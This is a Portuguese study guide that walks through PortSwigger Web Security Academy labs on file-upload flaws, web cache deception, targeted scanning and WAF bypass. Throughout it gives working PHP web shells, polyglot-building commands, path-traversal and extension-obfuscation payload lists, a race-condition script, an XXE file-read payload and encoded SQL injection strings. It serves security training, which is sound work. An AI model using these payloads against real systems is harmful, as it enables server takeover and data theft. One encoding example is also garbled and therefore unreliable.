# Segurança Web — File Upload, Web Cache Deception e Essential Skills
## PortSwigger Web Security Academy — Guia Completo em Português

---

# PARTE 1 — FILE UPLOAD VULNERABILITIES

## Conceito Geral

Vulnerabilidades de upload de arquivo ocorrem quando um servidor web permite que usuários façam upload de arquivos sem validar adequadamente nome, tipo MIME, conteúdo ou tamanho. Se o servidor armazenar e executar esses arquivos, o impacto pode ir de XSS até RCE (Remote Code Execution) completo.

### Fluxo de ataque típico

1. Identificar o endpoint de upload (avatar, imagem de perfil, documento)
2. Tentar fazer upload de um arquivo `.php` com conteúdo malicioso
3. Descobrir onde o arquivo é armazenado (ex.: `/files/avatars/`)
4. Acessar o arquivo via browser/curl para executar o código

### Web Shell PHP básico

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

Web shell interativo (acesso a comandos arbitrários):

```php
<?php system($_GET['cmd']); ?>
```

Uso: `GET /files/avatars/shell.php?cmd=id`

---

## LAB 1 — Remote Code Execution via Web Shell Upload
**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload

### Descrição

O servidor aceita qualquer arquivo sem validar extensão ou tipo. Basta fazer upload de um `.php` e acessá-lo diretamente.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Acesse "My Account" → seção de upload de avatar
3. Crie o arquivo `shell.php` com o conteúdo:
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
4. Faça upload do arquivo normalmente
5. Intercepte no Burp e confirme que o servidor respondeu com 200 e armazenou em `/files/avatars/shell.php`
6. Navegue até `GET /files/avatars/shell.php`
7. A resposta conterá o segredo de Carlos — copie e submeta

### O que aprender

- Ausência total de validação de extensão
- Servidor configurado para executar PHP em diretórios de upload
- Verifique sempre o diretório onde o arquivo é salvo via resposta HTTP ou código-fonte

---

## LAB 2 — Web Shell Upload via Content-Type Restriction Bypass
**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-content-type-restriction-bypass

### Descrição

O servidor valida apenas o cabeçalho `Content-Type`, não a extensão real do arquivo. Ao modificar o Content-Type para `image/jpeg`, a validação passa mas o arquivo ainda é interpretado como PHP.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Crie o arquivo `shell.php`:
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
3. Tente fazer o upload normalmente — o servidor rejeita "application/octet-stream" ou "text/plain"
4. No Burp Proxy, intercepte a requisição de upload
5. Modifique o cabeçalho `Content-Type` da parte do arquivo de `application/octet-stream` para `image/jpeg`
6. Mantenha o nome do arquivo como `shell.php` e o conteúdo PHP
7. Encaminhe a requisição — o servidor aceita
8. Acesse `GET /files/avatars/shell.php` para executar e obter o segredo

### Payload da requisição multipart modificada

```
Content-Disposition: form-data; name="avatar"; filename="shell.php"
Content-Type: image/jpeg          <-- MODIFICADO AQUI

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

### O que aprender

- Nunca confiar apenas no Content-Type enviado pelo cliente
- O servidor deve verificar o conteúdo real do arquivo (magic bytes)
- Usar `file_get_contents` e validar assinatura do formato (ex.: `FF D8 FF` para JPEG)

---

## LAB 3 — Web Shell Upload via Path Traversal
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-path-traversal

### Descrição

O servidor bloqueia execução de PHP no diretório de avatares (`/files/avatars/`) mas não em diretórios superiores. A vulnerabilidade está no parâmetro `filename` do formulário multipart: ao injetar `../` é possível salvar o arquivo fora do diretório restrito.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Tente upload normal de `shell.php` — o servidor aceita o arquivo mas não o executa (retorna o código PHP como texto)
3. Intercepte a requisição de upload no Burp
4. No parâmetro `filename`, tente primeiro `../shell.php` — o servidor pode sanitizar diretamente
5. Se sanitizar, use URL encoding: mude o nome para `..%2fshell.php`
   - O servidor decodifica `%2f` para `/` DEPOIS da sanitização
6. A requisição ficará assim:

```
Content-Disposition: form-data; name="avatar"; filename="..%2fshell.php"
Content-Type: application/octet-stream

<?php echo file_get_contents('/home/carlos/secret'); ?>
```

7. O arquivo é salvo em `/files/shell.php` (um nível acima de `avatars/`)
8. Acesse `GET /files/shell.php` para executar e obter o segredo

### Variações de bypass de path traversal

```
../shell.php
..%2fshell.php
..%252fshell.php   (double URL encoding)
....//shell.php    (alternativo se remover ../)
```

### O que aprender

- Sanitização de `../` deve ser feita APÓS decodificação URL
- Verificar o diretório de destino final, não apenas o nome informado
- Usar `basename()` no PHP ou equivalente para extrair apenas o nome do arquivo

---

## LAB 4 — Web Shell Upload via Extension Blacklist Bypass
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-extension-blacklist-bypass

### Descrição

O servidor usa uma blacklist de extensões (`.php`, `.php3`, `.php5` etc.) mas é possível contornar via upload de um arquivo de configuração Apache (`.htaccess`) que mapeia uma extensão personalizada para o tipo executável PHP.

### Passo a Passo

**Etapa 1 — Upload do .htaccess malicioso**

1. Faça login com `wiener:peter`
2. Intercepte a requisição de upload no Burp
3. Substitua o arquivo por:
   - Nome: `.htaccess`
   - Content-Type: `text/plain`
   - Conteúdo:
     ```
     AddType application/x-httpd-php .l33t
     ```
4. Envie a requisição — o servidor aceita `.htaccess`

**Etapa 2 — Upload do Web Shell com extensão customizada**

5. Faça um novo upload com:
   - Nome: `shell.l33t`
   - Content-Type: `image/jpeg` (ou qualquer tipo aceito)
   - Conteúdo:
     ```php
     <?php echo file_get_contents('/home/carlos/secret'); ?>
     ```
6. Acesse `GET /files/avatars/shell.l33t`
7. O Apache lê o `.htaccess`, interpreta `.l33t` como PHP e executa o script

### Por que funciona

O Apache lê arquivos `.htaccess` por padrão em cada diretório. A diretiva `AddType` instrui o servidor a tratar todos os arquivos `.l33t` como código PHP executável.

### Extensões alternativas (sem precisar de .htaccess)

Extensões que muitos servidores PHP ainda reconhecem:
- `.php3`, `.php4`, `.php5`, `.php7`, `.php8`
- `.phtml`, `.phar`, `.phps`
- `.shtml` (para Apache SSI)

### O que aprender

- Blacklists são inerentemente incompletas
- Nunca permitir upload de `.htaccess` ou `.user.ini`
- Preferir whitelists de extensões permitidas

---

## LAB 5 — Web Shell Upload via Obfuscated File Extension
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-obfuscated-file-extension

### Descrição

O servidor bloqueia extensões `.php` por blacklist, mas a validação é feita antes de processar o null byte. Injetando `%00` no nome do arquivo, a string é truncada no null byte durante a execução no servidor, resultando no arquivo sendo salvo como `.php`.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Tente upload normal de `shell.php` — bloqueado
3. Intercepte no Burp e mude o `filename` para: `shell.php%00.jpg`
4. O Content-Type pode ser `image/jpeg`
5. Envie a requisição

**O que acontece internamente:**
- Validação lê `shell.php%00.jpg` → a extensão final é `.jpg` → passa na blacklist
- Ao salvar o arquivo, a função C de nível baixo interpreta `%00` como terminador de string
- O arquivo é salvo como `shell.php`

6. Acesse `GET /files/avatars/shell.php` para obter o segredo

### Outras técnicas de ofuscação de extensão

```
shell.php%00.jpg          (null byte)
shell.php%0a.jpg          (newline)
shell.PHP                 (case variation)
shell.php.                (trailing dot — Windows remove trailing dots)
shell.php%20              (trailing space — Windows remove)
shell.pHp5                (case + versão alternativa)
shell.php::$DATA          (NTFS alternate data stream — Windows)
```

### O que aprender

- Null byte injection (`%00`) trunca strings em linguagens C/C++
- A validação deve ser feita depois de toda normalização/decodificação
- Em PHP moderno (>= 5.3.4), `move_uploaded_file()` é seguro contra null bytes — o problema está em código legado

---

## LAB 6 — Remote Code Execution via Polyglot Web Shell Upload
**Nível:** Expert  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-polyglot-web-shell-upload

### Descrição

O servidor valida o conteúdo real do arquivo usando magic bytes para confirmar que é uma imagem legítima. A solução é criar um arquivo **polyglot** — simultaneamente uma imagem JPEG válida E um script PHP executável — embutindo o payload PHP nos metadados EXIF da imagem.

### O que é um arquivo Polyglot

Um polyglot é um arquivo válido em dois formatos ao mesmo tempo. No caso JPEG+PHP:
- Os primeiros bytes são `FF D8 FF` (header JPEG válido) → passa na validação de magic bytes
- O payload PHP está nos metadados EXIF (campo Comment) → executado pelo interpretador PHP

### Passo a Passo

**Usando ExifTool (linha de comando):**

```bash
# Instalar exiftool se necessário
sudo apt install libimage-exiftool-perl

# Criar o polyglot: injeta PHP no campo Comment de uma imagem legítima
exiftool -Comment="<?php echo 'INICIO ' . file_get_contents('/home/carlos/secret') . ' FIM'; ?>" imagem.jpg -o polyglot.php

# Verificar que o payload está nos metadados
exiftool polyglot.php
```

**Etapas no Lab:**

1. Faça login com `wiener:peter`
2. Baixe qualquer imagem JPEG válida (ou use um avatar existente)
3. Execute o comando ExifTool acima para criar `polyglot.php`
4. Faça upload de `polyglot.php` — o servidor valida os magic bytes JPEG e aceita
5. Acesse `GET /files/avatars/polyglot.php`
6. O servidor PHP executa o arquivo e retorna o conteúdo entre INICIO e FIM

**Resposta esperada:**
```
...dados binários JPEG... INICIO uH3k9mNpQ2... FIM ...dados binários...
```

Use a busca do Burp no painel de resposta para encontrar "INICIO" e copiar o segredo.

### Método alternativo — embutir PHP direto no binário JPEG

```python
# Criar um JPEG mínimo com PHP nos metadados
with open('polyglot.php', 'wb') as f:
    # Header JPEG válido
    f.write(b'\xff\xd8\xff\xe0\x00\x10JFIF\x00\x01\x01\x00\x00\x01\x00\x01\x00\x00')
    # Comentário com PHP
    payload = b"<?php echo file_get_contents('/home/carlos/secret'); ?>"
    f.write(b'\xff\xfe')  # Marcador de comentário JPEG
    f.write(len(payload).to_bytes(2, 'big') + b'\x00\x00')
    f.write(payload)
    # Footer JPEG
    f.write(b'\xff\xd9')
```

### O que aprender

- Validação de magic bytes é necessária mas insuficiente
- Metadados de imagem (EXIF) não são inspecionados pelo servidor antes de executar
- Solução: usar bibliotecas de imagem (GD, ImageMagick) para re-processar a imagem e remover metadados antes de salvar

---

## LAB 7 — Web Shell Upload via Race Condition
**Nível:** Expert  
**URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-race-condition

### Descrição

O servidor processa uploads em duas etapas:
1. Salva o arquivo temporariamente no diretório de upload
2. Valida o arquivo e o move ou o exclui

A janela de tempo entre as etapas 1 e 2 é a vulnerabilidade. Se conseguirmos acessar o arquivo durante essa janela (fração de segundo), o PHP é executado antes da exclusão.

### Conceito de Race Condition

```
[Upload envia shell.php]
        ↓
[Servidor salva TEMPORARIAMENTE em /files/avatars/shell.php]   ← JANELA DE EXPLORAÇÃO
        ↓
[Validação detecta que não é imagem → EXCLUI o arquivo]
```

### Passo a Passo com Burp Suite

**Método 1 — Burp Repeater em paralelo:**

1. Faça login com `wiener:peter`
2. Crie `shell.php`:
   ```php
   <?php echo file_get_contents('/home/carlos/secret'); ?>
   ```
3. Intercepte o upload no Burp Repeater (aba R1)
4. Crie uma segunda aba no Repeater (R2) com:
   ```
   GET /files/avatars/shell.php HTTP/1.1
   Host: <LAB-ID>.web-security-academy.net
   ```
5. No Burp Repeater, selecione ambas as abas → botão direito → "Send group in parallel"
6. Repita várias vezes até capturar a resposta com o segredo na aba R2

**Método 2 — Burp Intruder com null payloads:**

1. Configure o upload de `shell.php` no Intruder
2. Tipo de ataque: Sniper com posição vazia
3. Payload: Null payloads, repetir continuamente
4. Em paralelo no Repeater, envie o GET para o arquivo repetidamente
5. Quando o Repeater retornar o conteúdo PHP executado → capture o segredo

**Método 3 — Turbo Intruder (mais eficiente):**

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=10)
    
    # Upload do shell
    engine.queue(target.req, gate='race1')
    
    # Múltiplas requisições de acesso paralelas
    for i in range(5):
        engine.queue('''GET /files/avatars/shell.php HTTP/1.1\r\nHost: TARGET\r\n\r\n''', gate='race1')
    
    engine.openGate('race1')

def handleResponse(req, interesting):
    if 'carlos' in req.response:
        table.add(req)
```

### Características da janela de race condition

- Janela típica: 1-100 milissegundos
- Pode ser necessário repetir dezenas de vezes
- Conexões simultâneas (parallel sending) são essenciais

### O que aprender

- Processamento assíncrono de arquivos cria janelas de ataque
- A solução é validar ANTES de salvar (não depois)
- Ou usar diretórios temporários inacessíveis via web durante a validação

---

# PARTE 2 — WEB CACHE DECEPTION

## Conceito Geral

Web Cache Deception (WCD) é uma vulnerabilidade em que o atacante engana o cache para armazenar respostas que contêm dados sensíveis e privados de outro usuário. Quando a vítima acessa a URL manipulada, o cache armazena a resposta autenticada dela, e o atacante acessa a mesma URL e recebe a resposta do cache com os dados da vítima.

### Fluxo de ataque

```
1. Atacante descobre endpoint sensível: /my-account
2. Atacante cria URL manipulada: /my-account/fake.js (ou similar)
3. Atacante envia o link para a vítima via engenharia social
4. Vítima (autenticada) acessa a URL → servidor retorna dados reais da conta
5. Cache armazena a resposta (pois detecta extensão .js = estático)
6. Atacante acessa a mesma URL → recebe dados da vítima do cache
```

### Por que o cache é enganado

O cache usa regras baseadas na URL para decidir o que armazenar. Se a regra diz "armazenar qualquer URL que termine em `.js`", e o servidor ignora a parte `/fake.js` da URL, o cache armazena a resposta autenticada como se fosse conteúdo estático público.

---

## LAB 1 — Exploiting Path Mapping for Web Cache Deception
**Nível:** Apprentice  
**URL:** https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-path-mapping

### Descrição

O servidor trata `/my-account/qualquer-coisa` como `/my-account` (REST-style path mapping). O cache, ao ver `/my-account/fake.js`, aplica regra de cache para arquivos estáticos `.js` e armazena a resposta.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Acesse `/my-account` e note que contém informações sensíveis (API key)
3. Teste se o path mapping funciona: acesse `/my-account/fake.js`
   - Observe se a resposta é idêntica à de `/my-account`
   - Observe os cabeçalhos: `X-Cache: miss` ou `Cache-Control`
4. Acesse `/my-account/fake.js` uma segunda vez → `X-Cache: hit` confirma que o cache está armazenando
5. **Entrega do link para a vítima:**
   - Use a funcionalidade "Go to exploit server"
   - Configure o exploit para redirecionar carlos para a URL maliciosa:
     ```html
     <script>location='/my-account/fake.js'</script>
     ```
   - Ou use o painel de "Deliver exploit to victim"
6. Acesse `/my-account/fake.js` como atacante (sem autenticação ou com sua sessão)
7. A resposta do cache conterá os dados de Carlos, incluindo a API key
8. Submeta a API key

### Cabeçalhos para verificar

```
X-Cache: miss    → servidor respondeu diretamente (ainda não está em cache)
X-Cache: hit     → resposta veio do cache (exploração funcionou)
Cache-Control: max-age=30   → indica que a resposta pode ser cacheada
```

---

## LAB 2 — Exploiting Path Delimiters for Web Cache Deception
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-path-delimiters

### Descrição

O servidor e o cache interpretam delimitadores de forma diferente. Por exemplo, o servidor pode tratar `;` como delimitador de parâmetro (ignorando tudo após), enquanto o cache o trata como parte do caminho e aplica regra baseada na extensão `.js` que aparece depois.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Teste diferentes caracteres delimitadores na URL adicionando sufixo estático:
   - `/my-account;fake.js`
   - `/my-account?fake.js`
   - `/my-account#fake.js`
   - `/my-account%23fake.js` (# URL-encoded)
   - `/my-account%3bfake.js` (;  URL-encoded)
3. Para cada variação, verifique:
   - Se a resposta é idêntica à de `/my-account` (servidor ignora o sufixo)
   - Se os cabeçalhos indicam que o cache está armazenando
4. Use o Burp Intruder para testar automaticamente a lista de delimitadores fornecida pelo PortSwigger:
   - **IMPORTANTE:** Desabilite URL encoding automático no Intruder (Payload encoding → desmarcar)
5. Quando encontrar o delimitador correto (ex.: `;`) que faz o cache armazenar:
   - Envie a URL `/my-account;fake.js` para a vítima
6. Acesse a URL após a vítima visitar → obtenha dados do cache

### Lista de delimitadores para testar

```
;
?
#
%23  (#)
%3b  (;)
%09  (tab)
%0a  (newline)
%0d  (carriage return)
%00  (null byte)
%2f  (/)
%26  (&)
```

---

## LAB 3 — Exploiting Origin Server Normalization for Web Cache Deception
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-origin-server-normalization

### Descrição

O servidor de origem normaliza URLs (ex.: `/my-account/..%2f..` → `/my-account`), mas o cache não normaliza e aplica regras com base na URL literal. Isso permite que o atacante construa URLs que o servidor interpreta como `/my-account` mas o cache trata como um caminho diferente sujeito a cache.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Teste path traversal normalizado: acesse `/my-account/..%2fmy-account`
   - Se o servidor normalizar, a resposta será idêntica à de `/my-account`
3. Tente URLs que o servidor normaliza mas levam a extensões cacheáveis:
   - `/static/..%2fmy-account`
   - `/resources/..%2fmy-account`
   - O cache vê `/static/..%2fmy-account` → aplica regra de `/static/` → faz cache
   - O servidor normaliza para `/my-account` → retorna dados sensíveis autenticados
4. Confirme via `X-Cache: hit` na segunda requisição
5. Entregue a URL manipulada para a vítima e acesse o cache

### Técnica de descoberta

```
# Verificar quais diretórios têm regra de cache
GET /static/test.js → X-Cache: miss, Cache-Control: max-age=...
GET /resources/test.js → X-Cache: miss, Cache-Control: max-age=...

# Combinar com path traversal
GET /static/..%2fmy-account → se servidor normaliza, retorna /my-account
                             → se cache usa regra de /static/, faz cache da resposta
```

---

## LAB 4 — Exploiting Cache Server Normalization for Web Cache Deception
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-cache-server-normalization

### Descrição

O inverso do Lab 3: aqui o cache normaliza a URL, mas o servidor de origem não. O atacante constrói uma URL que o cache normaliza para um caminho com regra de cache, mas o servidor interpreta como o endpoint sensível.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Teste URLs com path traversal que o cache pode normalizar:
   - `/my-account%2f%2e%2e%2fstatic/test.js`
   - Cache vê `..` e normaliza para `/static/test.js` → aplica regra de cache para `/static/`
   - Servidor não normaliza e interpreta a URL literal → pode retornar 404 ou redirecionar
3. Identifique a combinação em que:
   - Cache faz cache (X-Cache: hit na segunda requisição)
   - Servidor retorna os dados sensíveis da conta
4. Use Burp Intruder para testar variações de encoding de path traversal
5. Entregue a URL para a vítima e acesse o cache

---

## LAB 5 — Exploiting Exact-Match Cache Rules for Web Cache Deception
**Nível:** Expert  
**URL:** https://portswigger.net/web-security/web-cache-deception/lab-wcd-exploiting-exact-match-cache-rules

### Descrição

O cache usa regras de match exato (ex.: armazena apenas requisições para `/` ou paths específicos). A exploração envolve técnicas mais sofisticadas como "fat GET" (enviar corpo em requisição GET), manipulação de método HTTP, ou abuso de headers como `X-Original-URL` e `X-Rewrite-URL` para fazer o cache cachear respostas que o servidor serve de outro endpoint.

### Técnicas para regras de match exato

**Técnica 1 — Fat GET (corpo em GET):**
```http
GET /my-account HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

_method=POST&data=value
```
O cache vê `GET /my-account` e aplica regra. O servidor pode processar o corpo.

**Técnica 2 — Header Override (X-Original-URL):**
```http
GET / HTTP/1.1
Host: target.com
X-Original-URL: /my-account
```
O cache vê `GET /` → aplica regra de cache para `/`. O servidor usa `X-Original-URL` para rotear para `/my-account`.

**Técnica 3 — Header X-Rewrite-URL:**
```http
GET / HTTP/1.1
Host: target.com
X-Rewrite-URL: /my-account
```

### Passo a Passo Geral

1. Identifique qual URL tem regra de cache exato (ex.: requisições para `/` são cacheadas)
2. Descubra se o servidor respeita headers de override como `X-Original-URL`
3. Construa a requisição combinando a URL cacheada com o header que redireciona para `/my-account`
4. Confirme que o cache armazena a resposta com dados sensíveis
5. Entregue o exploit para a vítima e acesse o cache

---

## Resumo: Metodologia de Ataque WCD

```
1. Identificar endpoints com dados sensíveis (autenticação necessária)
2. Testar se sufixos de extensão estática afetam o cache: /my-account/x.js
3. Testar delimitadores: /my-account;x.js, /my-account?x.js
4. Testar normalizações: /static/../my-account, /my-account/..%2fstatic/x.js
5. Confirmar via X-Cache: hit
6. Entregar URL para vítima → aguardar visita → coletar do cache
```

---

# PARTE 3 — ESSENTIAL SKILLS

## Conceito Geral

A seção Essential Skills da PortSwigger foca em habilidades transversais necessárias para exploração avançada:
1. Usar o Burp Scanner de forma direcionada durante testes manuais
2. Ofuscar ataques usando encodings para bypass de WAFs e filtros

---

## LAB 1 — Discovering Vulnerabilities Quickly with Targeted Scanning
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-discovering-vulnerabilities-quickly-with-targeted-scanning

### Descrição

O lab ensina a usar o Burp Scanner não para varredura completa do site, mas de forma cirúrgica em endpoints específicos suspeitos. Isso economiza tempo e foca os esforços em áreas mais prováveis de serem vulneráveis.

### Passo a Passo

1. Faça login e explore a aplicação manualmente
2. Identifique endpoints que parecem processar dados do usuário (parâmetros de busca, IDs, formulários)
3. No Burp Proxy History, encontre uma requisição interessante (ex.: verificação de estoque)
4. Clique com botão direito na requisição → "Do active scan"
5. O Burp Scanner fará scan direcionado naquele endpoint específico
6. Verifique os resultados em Target → Issues
7. Identifique a vulnerabilidade (geralmente XXE ou SSRF em verificação de estoque XML)
8. Explore manualmente com base nos achados do scanner

### Dica de abordagem

```
Endpoints prioritários para scan direcionado:
- Funcionalidades de busca/filtro com parâmetros
- APIs REST com parâmetros de ID
- Formulários com dados XML/JSON
- Verificações de estoque/preço
- Importação/exportação de dados
```

### Resultado típico do lab

O scanner identifica **XXE injection** na funcionalidade de verificação de estoque. A exploração manual envolve:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE stockCheck [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
```

---

## LAB 2 — Scanning Non-Standard Data Structures
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/essential-skills/using-burp-scanner-during-manual-testing/lab-scanning-non-standard-data-structures

### Descrição

O lab apresenta uma vulnerabilidade em uma estrutura de dados não padrão (cookie com múltiplos campos separados por `:`). O Burp Scanner padrão não reconhece automaticamente os pontos de injeção dentro do cookie. A habilidade aqui é selecionar manualmente o ponto de inserção para o scanner.

### Passo a Passo

1. Faça login com `wiener:peter`
2. Observe o cookie de sessão — ele contém algo como: `wiener:token123abc` (usuário + token separados por `:`)
3. No Burp Proxy, clique com botão direito na requisição → "Scan selected insertion point"
4. Selecione a parte do usuário no cookie (`wiener`)
5. O scanner testará injeções nesse ponto específico
6. Identifique a vulnerabilidade descoberta (pode ser XSS, SQLi ou command injection dependendo do lab)
7. Explore manualmente usando o payload indicado pelo scanner
8. O objetivo é deletar o usuário `carlos`

### O que aprender

- Estruturas não padrão: `user:token`, `base64(json)`, `field1|field2|field3`
- O Burp pode ser direcionado para partes específicas de cookies ou headers
- Decodificar cookies em base64 antes de analisar

### Como usar "Scan selected insertion point"

```
1. No Proxy → clique direito na requisição → "Send to Intruder"
2. Em Intruder → selecione o ponto de dados suspeito com o mouse
3. Clique direito → "Scan selected insertion point"
4. OU: clique direito no proxy → "Scan selected insertion point" diretamente
```

---

## LAB 3 — SQL Injection with Filter Bypass via XML Encoding
**Nível:** Practitioner  
**URL:** https://portswigger.net/web-security/sql-injection/lab-sql-injection-with-filter-bypass-via-xml-encoding

### Descrição

A aplicação possui uma verificação de estoque que aceita XML. Um WAF bloqueia payloads SQL óbvios como `UNION SELECT`. A solução é usar **XML entity encoding** para ofuscar o payload e contornar o WAF, enquanto o servidor backend decodifica normalmente.

### Conceito de Ofuscação via Encoding

O WAF inspeciona a requisição como texto. Se o payload `UNION SELECT` for codificado como entidades XML:
- `U` → `&#85;` (decimal) ou `&#x55;` (hex)
- O WAF não reconhece "UNION SELECT" ofuscado
- O parser XML do servidor decodifica as entidades antes de executar a query
- O SQL chega ao banco de dados decodificado e funciona normalmente

### Passo a Passo

1. Teste a funcionalidade de verificação de estoque
2. Intercepte no Burp e observe que o corpo é XML:
   ```xml
   <?xml version="1.0" encoding="UTF-8"?>
   <stockCheck>
       <productId>1</productId>
       <storeId>1</storeId>
   </stockCheck>
   ```
3. Tente injetar `1 UNION SELECT NULL--` no `productId` → WAF bloqueia (403)
4. Use a extensão **Hackvertor** no Burp Suite para codificar o payload:
   - Selecione o payload
   - Hackvertor → Encode → XML entities (decimal ou hex)
5. O payload ofuscado ficará assim:
   ```xml
   <productId>1 &#85;&#78;&#73;&#79;&#78; &#83;&#69;&#76;&#69;&#67;&#84; NULL--</productId>
   ```
6. O WAF não bloqueia → o servidor XML decodifica → o banco executa
7. Continue a exploração normal de UNION-based SQLi:
   ```xml
   <productId>1 &#85;&#78;&#73;&#79;&#78; &#83;&#69;&#76;&#69;&#67;&#84; username||':'||password FROM users--</productId>
   ```
8. Obtenha as credenciais do administrador e faça login

### Técnicas de Encoding para Bypass de WAF

```
1. XML Entity Encoding (decimal):  UNION → &#85;&#78;&#73;&#79;&#78;
2. XML Entity Encoding (hex):       UNION → &#x55;&#x4e;&#x49;&#x4f;&#x4e;
3. HTML Entity Encoding:            < → &lt;  " → &quot;
4. URL Encoding:                    ' → %27   SPACE → %20
5. Double URL Encoding:             ' → %2527  / → %252f
6. Unicode Escapes:                 ' → '
7. Case variation:                  UNION → uNiOn, UnIoN
8. Comentários SQL:                 UNION → UN/**/ION
9. Whitespace alternativo:          UNION SELECT → UNION%09SELECT (tab)
```

---

# REFERÊNCIAS E RECURSOS ADICIONAIS

## Ferramentas essenciais para File Upload

```bash
# ExifTool - manipulação de metadados
sudo apt install libimage-exiftool-perl
exiftool -Comment="<?php system(\$_GET['c']); ?>" img.jpg -o shell.php

# Criação de arquivo mínimo JPEG válido + PHP (Python)
python3 -c "
data = b'\xff\xd8\xff\xe0' + b'<?php system(\$_GET[\"c\"]); ?>' + b'\xff\xd9'
open('polyglot.php','wb').write(data)
"

# FFmpeg - criar vídeo/áudio polyglot
ffmpeg -i input.mp4 -metadata comment='<?php system($_GET["c"]); ?>' output.php
```

## Extensões Burp Suite úteis

- **Hackvertor** — encoding/decoding avançado, essencial para bypass de WAF
- **Turbo Intruder** — requisições paralelas para race conditions
- **Upload Scanner** — automatiza testes de upload de arquivos
- **Param Miner** — descobre parâmetros escondidos em cache

## Headers HTTP relacionados a cache

```
Cache-Control: no-store          → não deve ser cacheado
Cache-Control: max-age=3600      → pode ser cacheado por 1 hora
X-Cache: miss                    → cache não tinha a resposta
X-Cache: hit                     → resposta veio do cache
Vary: Cookie                     → cache diferencia por cookie (mais seguro)
Surrogate-Control: no-store      → instrução para CDN não cachear
Age: 45                          → a resposta está em cache há 45 segundos
```
